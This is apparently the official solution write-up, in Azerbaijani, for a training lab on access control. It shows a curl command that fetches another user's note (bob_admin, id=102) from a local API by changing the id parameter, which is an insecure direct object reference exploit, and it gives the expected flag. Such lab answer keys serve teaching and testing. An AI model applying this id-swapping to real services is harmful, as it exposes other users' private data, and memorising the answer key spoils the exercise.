# M21-L05: Access control — Rəsmi Həll İzahı

`http://127.0.0.1:8088/api/notes?id=101` (Alice) yerinə `id=102` (bob_admin) parametrini sorğulayın:

```bash
curl -sf "http://127.0.0.1:8088/api/notes?id=102" | jq -r '.body' > /lab/workspace/answer.txt
```

Gözlənilən nəticə (`/lab/workspace/answer.txt`): `FLAG{real_idor_bola_lab}`
